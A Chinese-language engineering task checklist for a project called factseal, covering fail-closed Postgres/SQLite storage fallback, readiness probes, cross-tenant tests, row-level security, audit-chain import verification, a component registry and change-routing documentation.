- [x] **23.4 `storage::factory` 升级：`DATABASE_URL` 探活 + fail-closed + 显式回退**（P1 MVP·高）｜依赖：23.3｜来源：design §2.12.3，**必须新写**。`FACTSEAL_STORAGE=postgres|sqlite|auto`（默认 postgres）；`postgres`：读 `DATABASE_URL`→建池→`SELECT 1`→migrate，任一步失败且未开回退→**启动失败、进程非零退出、`readyz` 不通过**；`FACTSEAL_ALLOW_SQLITE_FALLBACK=1` 才允许回退并在健康端点标注 sqlite。**绝不静默降级为 allow**。验收：无 `DATABASE_URL` 未开回退→启动失败；开回退→回退 sqlite 且健康端点标注。
- [x] **23.5 健康端点标注后端 + `/readyz` 就绪探针（fail-closed）**（P1 MVP·高）｜依赖：23.4、22.6｜来源：**现有 `server.rs` `/health` 扩展 + `readyz` 必须新写**（design §2.8.3/§2.12.3）。`/healthz` 存活；`/readyz` = store 连通性 + active 策略已加载，未就绪不进入判定（fail-closed）；两处均标注当前后端 `postgres|sqlite`。验收：store 不可达→`readyz` 失败且不返回 allow。
- [x] **23.6 `deploy/docker-compose.yml` 本地 PG（固定镜像 digest）+ 连接串/初始化文档；`pg-it` feature gate**（P1 MVP·高）｜依赖：23.4｜来源：design §2.12.8；**必须新写** compose/文档。PG 固定 digest + `POSTGRES_*` + 端口 + volume；文档写 `DATABASE_URL=postgres://...` 与迁移步骤；PG 端到端测试以 `#[cfg(feature="pg-it")]`（或 testcontainers）标记，无 PG 时跳过、不阻断离线测试。验收：`docker compose up` 后可执行迁移并跑通审计/策略/WorkflowGuard 端到端。
- [x] **23.7 A1 测试矩阵（迁移/双后端对账/并发/fail-closed/跨租户/RLS/端点零退步/契约迁移/workflow_run 双端）**（P1 MVP·高）｜依赖：23.0–23.6｜来源：**design §2.14.1 存储各行**。用例：①迁移空库/重复/前向带存量；②同一操作分别落 PG/SQLite，比较判定+封签**逐字节一致**；③并发 append N（PG advisory lock）后无重复无空洞；④无 `DATABASE_URL` 未开回退→启动失败/readyz 失败；⑤显式回退标注；⑥A 查 B 租户→403 留痕；⑦（可选）RLS 开启后跨租户查询返回空；⑧**端点零退步（R-A1-2）**：异步化后重跑 A0 4 单测（`auth_member_allowed_nonmember_403`/`policy_versions_rollback_persist`/`audit_filters_by_tenant`/`policy_requires_proof_ref`）+ `workflow_check_three_steps_blocks`，断言 7 端点（decide/audit/policy GET/PUT/versions/rollback/workflow）响应字段、状态码、鉴权与演进前**逐字不变**；⑨**契约迁移（异步+tenant）**：同一组 10 方法（8 旧 + workflow 2 新）在 `SqliteStore` 上行为一致、含 tenant 收窄语义（R-A1-1/R-A1-3）；⑩**workflow_run 双端**：`put/get_workflow_run` 在 SQLite + PG 同 schema 同幂等（同键二次读首次结论，缺口③）。验收：①–⑩ 中非 PG 依赖项在**离线全绿**（PG 用例以 `pg-it` 门控，无 PG 时跳过不阻断，R-A1-12）；PG 环境下 ①–⑦、⑩ 全绿。

---

## 24. P1 MVP 收尾（A0/B0/A1 收尾，可选增强）

> **阶段 Done**：RLS 可选加固不替代应用层 `WHERE tenant`；存量留痕导入后 `verify` 通过；双后端对账纳入 evidence 门禁且能红。

- [x] **24.1 PG RLS 可选加固（不替代应用层过滤）**（P1·中）｜依赖：23.4｜来源：design §2.12.4；**必须新写** policy。`ENABLE ROW LEVEL SECURITY` + 每租户 policy 作纵深防御；应用层 `WHERE tenant` 仍是必须项。验收：开 RLS 后跨租户查询返回空且应用层过滤仍在。
- [x] **24.2 存量内存/文本留痕 → 表 导入器 `import_legacy` + 全链复校**（P1·中）｜依赖：23.3、22.5｜来源：design §2.12.4；**必须新写**迁移器。逐条走 `append` 重建链 → 导入后 `verify` 必须通过，否则宣布失败并回滚。验收：导入后 `verify`/锚点校验通过。**【§2.18.2/§2.18.4 补强 · R-PCLI-2/4 · 通用读回纪律】**：把「导入后 verify」通用化为「改状态操作后 / 不可逆操作前读回纪律」，在 `upgrade.sh`/`rollback.sh`/`release.sh`/迁移脚本**完成后**及**任何不可逆运维操作（删/清/覆盖）前**强制读回回验，不一致即中止并触发回滚、禁「假定成功」；读回校验项**全部复用既有可信能力、不新造第二套口径**：迁移/导入后→`verify` 审计链全链自洽 + active 策略已加载 + `/readyz` 就绪（复用 `evidence::chain::verify`、`/readyz`）；升级重启后→`/readyz` 就绪 + active 策略版本；发布部署后→全部产物 sha256 与 `manifest.proof.artifact_sha256` 一致（复用 `release.sh` sha256、`web/integrity.json`）；不可逆操作前→当前实际状态（链头/行数/版本）与预期一致（`verify`+`/audit`）；且 preflight（17.5）已含导入**前**校验。补充验收：迁移/导入后若链校验失败或 readyz 不就绪→操作判失败并回滚；发布后产物 sha256 与清单不符→判失败；不可逆操作前读回状态与预期不符→中止不执行；回验全部复用现有 verify/readyz/sha256 能力、无重复实现。
- [x] **24.3 双后端对账与存储契约纳入 evidence 门禁（能红）**（P1·中）｜依赖：23.7｜来源：**moonpub gates/evidence 思想**（P0 `gates.toml`/`evidence.json` 已有）。把「PG ↔ SQLite 判定/封签逐字节一致」「存储契约一致」登记为门禁负向样本，`--selftest` 造偏差必红。验收：注入双后端漂移→门禁失败并定位。

---

## 25. 组件 registry / 包契约 / 变更路由 / 运维边界（R-QOS-1~4 · 横切工程纪律）

> **本组定位**（design §2.21、spec §5.18）：把 qintopia-agent-os 判定的「适配后采纳」项（Q1+Q4 组件 registry/包契约、Q3 增量 reviewed-commit 部署准入、Q5 变更路由、Q6 运维边界）落为 factseal 的工程纪律与机读清单。**只借「组件契约结构化与机读化、发布-部署来源可信绑定、变更路由、运维边界」工程纪律，不搬 agent profile/memory/personality、不引 Node/npm 工具链、不做 Agent OS 域组织**（X-QOS-1/2 拒绝）；全部落在组件清单/文档/门禁脚本/部署清单层，shell/标准库/现有零依赖工具实现，**不进 `core`/`evidence` 运行时依赖**。Q3 主体（manifest/preflight/DRY/monitor/smoke）已由 §2.18（17.4/17.5/17.6/18.6）+ 19.6 覆盖，本组只做 Q3 增量（reviewed-commit 部署准入已并入 17.4/17.5）、Q1+Q4、Q5、Q6。
> **阶段 Done（EARS）**：7 个部署/发布组件在 registry 有条目且七类元数据齐、证据入口全部可达；包契约模板字段齐（缺字段文档门禁红）；变更路由索引可指认「改内核未重跑 proof/parity 或未更新诚实边界文档」；运维边界三声明成文且 `.gitignore` 覆盖 live 状态；全部零依赖、不进 `core`/`evidence`、不破断网 build。

- [x] **25.1 组件 registry 机读清单（7 组件七类元数据 + 证据入口可达）**（P5·横切）｜依赖：2.4、12.7、12.12、17.4｜来源：**qintopia-agent-os** 组件/包契约机读化（只借结构，不引 Node/npm/agent 运行时）+ design §2.21.1（R-QOS-1）：新增 `registry/components.toml`（单一事实源、版本化入仓，先覆盖 **7 个部署/发布组件** `core`/`evidence`/`service`/`web-wasm`/`mcp`/`cli`/`storage`），每组件登记**七类元数据**——`name` / `kind ∈ {pure_kernel,evidence,service,web_shell,transport,storage}` / `entry`（crate 源码入口）/ `depends_on`（依赖方向，核心不得反向依赖服务层）/ `contracts`（CLI 命令/MCP 工具/HTTP 端点/WASM 导出 ABI）/ `evidence{proof_chain[],ledger[],gates[]}`（证据入口，引用 PROOF_CHAIN 层号/ledger id/gates.toml 门禁名，须可达）/ `production_boundary`（明确不承诺什么）/ `decommission`（退役说明）。**与 blast radius（12.12）/deploy manifest（17.4）/gates.toml 互链不重复**：registry 管「组件是什么/契约/入口/退役」，blast radius 管「被攻破能/不能破坏什么」，二者互补交叉；显式声明「判定唯一权威在 `core`、任一前端/工具端不得各自决定判定」（红线②）。`scripts/registry_check.py`（零依赖）校验——七类字段齐 + `evidence` 引用层号/ledger id/gate 名可达（读 `PROOF_CHAIN.md`/`proofs/ledger.tsv`/`gates.toml`）+ `depends_on` 无反向边（core 不依赖 service）+ `--selftest`。**fail-closed**：清单缺失/解析失败/必填字段缺→文档门禁红，不静默跳过。**验收**：每组件七类元数据齐；证据入口悬空→红；缺组件/缺字段→文档门禁红；`depends_on` 无反向依赖；不把「有 registry 条目/契约齐备」表述为「已证安全」（红线⑥）；不进 `core`/`evidence`；**新增 `registry` gate（`python3 scripts/registry_check.py`）并同步 `gates.toml`+`coverage.toml`（负向样本：组件缺字段/证据入口悬空→校验红），gates↔coverage 一一对应、`--selftest` 可红**。
- [x] **25.2 包契约模板 + 文档门禁（每组件 README + 机读 manifest + tests/fixtures + 生产边界 + 退役）**（P5·横切）｜依赖：25.1｜来源：**qintopia-agent-os** 包契约（只借结构）+ design §2.21.1（R-QOS-1 · Q4）：建立每组件统一**包契约模板**——README（职责/边界）+ 机读 manifest（复用 25.1 七类元数据）+ `tests`/`fixtures` 指针 + production boundary notes（生产边界/不承诺什么）+ rollback/decommission notes（退役说明）；缺字段即**文档门禁红**。**与 12.12/20.3 分工**：registry/契约管「组件是什么/入口/退役」，blast radius 管「能/不能破坏什么」，HONESTY_MATRIX 管「按能力不保证什么」，三者交叉链接不互替。**验收**：模板字段齐；缺 README/生产边界/退役说明→文档门禁红；与 25.1 registry 同载体、不重复维护；不引 Node/npm；缺字段由 `registry` gate（`scripts/registry_check.py`）覆盖、`coverage.toml` 登记负向样本（保持 gates.toml↔coverage 一一对应）；不进 `core`/`evidence`；`--selftest` 缺字段样本可红。
- [x] **25.3 变更路由索引（改 X → 同步文档/门禁/证据 · 最小机读）**（P5·横切）｜依赖：19.8、12.x、20.3、20.4｜来源：**qintopia-agent-os** change-routing-index（只借结构）+ design §2.21.3（R-QOS-3）：新增 `docs/CHANGE_ROUTING.md`，按变更类型给出「须同步更新哪些文档 / 须重跑哪些门禁与证明（对应 `gates.toml` 项）/ 须重录哪些证据（receipt/stale 校验）」映射，覆盖 **8 类**：改判定内核（core/gate）、改规则数据（rules-data）、改证据·封签（evidence/canonical）、改服务·存储、改前端、改证明 harness、改策略语义、改部署脚本；可选最小机读 `registry/change_routing.json`（`{change_type:[{docs[],gates[],evidence[]}]}`）。**与 `gates.toml`（单一门禁事实源）、12.x 证据 stale、12.9 进度路线图互相引用、不各自维护第二套清单**。`scripts/change_routing_check.py`（先文档后硬门禁，`change-routing` gate `required=false`）校验引用的 gate 名/文档路径**真实存在**（悬空即红）。**验收**：映射表齐 8 类；「改内核/规则却未按路由重跑对应 proof/parity gate 或未更新诚实边界文档」可被路由表指认；路由表引用的 gate 名/文档路径均真实存在（悬空→红）；不新增运行时依赖；`coverage.toml` 登记负向样本（路由表引用不存在的 gate/文档→红），保持 gates.toml↔coverage 一一对应；零依赖、不进 `core`/`evidence`。

---

## 附 A：前 10 个「优先复用可最快提速」任务

> 这些任务**可直接复制/最小适配**现有资产，投入产出比最高，建议优先批量落地。
>
> **【最高优先·本次新增】** P1 生产化的最短路径是先做第 21–23 组的 **A0 → B0 → A1** MVP 序列（去每请求 open → WorkflowGuard 3 步闭环 → Postgres 落地，全部旁路增量、可离线验证；`design §2.14.2`），再考虑下列移植提速项。

1. **1A.1–1A.10 Web 逻辑迁 WASM / 前端纯壳化**：直接复用 **roselet** 加载封装 + **assay** canonical/seal + P0 `core`/`evidence`/`receipt`，一次性清偿前端技术债、锁定三端逐字节一致——**本次最高优先、最先落地**（后续 P1/P2/P4 前端任务均以此为基座）。
2. **13.1 移植 avakill YAML policy → `rules-data/commands.toml`**：规则库整体搬运，改格式即可用。
3. **7.1 + 7.2 移植 avakill `setup` + laya-guard `install`**：一键装（写配置+备份+diff+撤销）直接复用成熟实现。
4. **13.2 移植 cc-safety-net 命令语义解析**：替换现有 `normalize` 硬编码，识破 sudo/env/bash -c。
5. **13.3 移植 laya-guard 命令链拆分/敏感路径/离线 fallback**：补齐最坏胜出骨架。
6. **12.1 移植 google/anneal receipt 三栏 → `ProofReceipt`**：三栏结构直接映射，P3 receipt 一步到位。
7. **10.1–10.3 移植 assay FiresSpec/Parity/ruleparity**：扩规则入 Lean+对账的范式现成。
8. **4.2 移植 yucun 哈希链结构验证 → `store` 链校验**：审计链校验逻辑直接搬。
9. **19.1 移植 moonpub gates/evidence/gitleaks/pre-commit**：门禁+证据体系整套接入。
10. **5.2 移植 avakill policy 解析 → `policy.toml` 强校验**：校验骨架最小适配。

## 附 B：需求覆盖对照

| 需求章节 | 对应任务组 |
|---|---|
| §0 基线 / 零退步 / P0 修正 | 1、1A、20.1 |
| §5.1 性能（P99） | 18.3 |
| §5.2 可靠性（fail-closed/三端一致） | 2.2、9.5、18.2、20.2 |
| §5.3 安全性（鉴权/租户/签名/防绕过/SRI-CSP） | 3.x、15.x、16.2、16.3 |
| §5.4 合规（持久留痕/可追溯/合规包） | 4.x、19.2 |
| §5.5 可维护性（日志/指标/追踪） | 6.x |
| §5.6 兼容性（版本化/迁移） | 2.6、4.5、5.1 |
| §5.7 形式化保证 / §6.2 双层证明 / P3 | 10.x、11.x、12.x、20.x |
| §5.13 svm-antt 形式化纪律（R-SVMA-1 证明链分层/量化范围、R-SVMA-2 简化清单、R-SVMA-3 无洞无未登记公理门禁、R-SVMA-4 证明↔版本/规则组合绑定） | 12.1、12.7、12.8、12.2–12.5、5.3、5.7、19.8、20.3 |
| §5.19 认证与凭据接入（HTTP 鉴别 / R-CRED-1~7） | 3.5、3.4、9.2、17.2、17.3、19.7、20.2、20.3、4.1/23.x |
| §5.8 前端 WASM / §6.9 Web 三屏 / 前端纯壳（§2.11） | 1.6、**1A.x**、5.6、7.4、16.1、16.2 |
| §5.9 证据与门禁 / §6.4 留痕 | 4.x、19.x |
| §5.10 供应链与发布 | 19.5、19.6、19.7 |
| §5.11 持久化存储双后端（PG 主用 / SQLite 回退） | 21.x(A0)、23.x(A1)、24.x |
| §6.14 WorkflowGuard 工作流级闸门 | 22.x(B0) |
| §6.1 策略定义/版本/发布 | 5.x |
| §6.3 操作前判定（闸门核心） | 1.1–1.2、2.x、3.x、6.x |
| §6.5 鉴权与多租户 | 3.x |
| §6.6 配置中心与可观测 | 6.x |
| §6.7 真实集成与一键安装 | 7.x、8.x |
| §6.8 HTTP/OpenAPI + SDK | 9.x |
| §6.10 规则库/追踪/防绕过/签名 | 13.x、14.x、15.x、16.3 |
| §6.11 部署与可靠性 | 17.x、18.x |
| §6.12 本地优先与人工确认 | 1.x、7.x |
| §6.13 脱敏与合规包 | 15.x、19.7 |
| §7 分阶段路线图 Done | 20.1 |
| §8 数据约束 | 2.1、3.1、4.1、5.1 |
| 复用来源（assay/yucun/roselet/chime/moonpub/cc-safety-net/avakill/laya-guard/invariant/anneal） | 全文每任务「来源」标注 |

## 附录 C：架构决策新增任务

- [x] **P4-签名.1** 服务层 Ed25519 签名证据包（`ed25519` crate；复用 `core::receipt` 内容 + anneal receipt 精神）
- [x] **P4-锚定.1** 核心链锚定：`AuditEntry`/`receipt` 加 `chain_len`+`head_seal`；`verify(anchor)` 包含校验（复用现有 `evidence::chain`）
- [ ] **P4-完整性.1** 构建脚本注入 wasm sha256 → `web/integrity.json` + 前端加载前 fail-closed 比对（复用 roselet wasm 加载封装）
- [x] **P2-服务端.1** 服务端权威判定 API（axum，服务层），客户端不承载权威（对应 design 附录 Z-4）

## 附录 D：来源补充任务（simple-zanzibar / qintopia-agent-os）

- [x] **P1-3.x（鉴权）**：引入 `simple-zanzibar = "0.2.1"`（服务层），封装 `ZanzibarEngine`——租户/角色/资源 check/lookup/expand；schema DSL 定义 factseal 的 tenant/role/resource/relation。
- [x] **P2/P4（治理）**：参考 `qintopia-agent-os` 的 registry(yaml)、agent allowed/forbidden、workflow、deploy smoke/rollback 结构（借结构，不搬 TS）。
- [x] （可选）接 `release-please` 自动 changelog（借鉴 qintopia）。
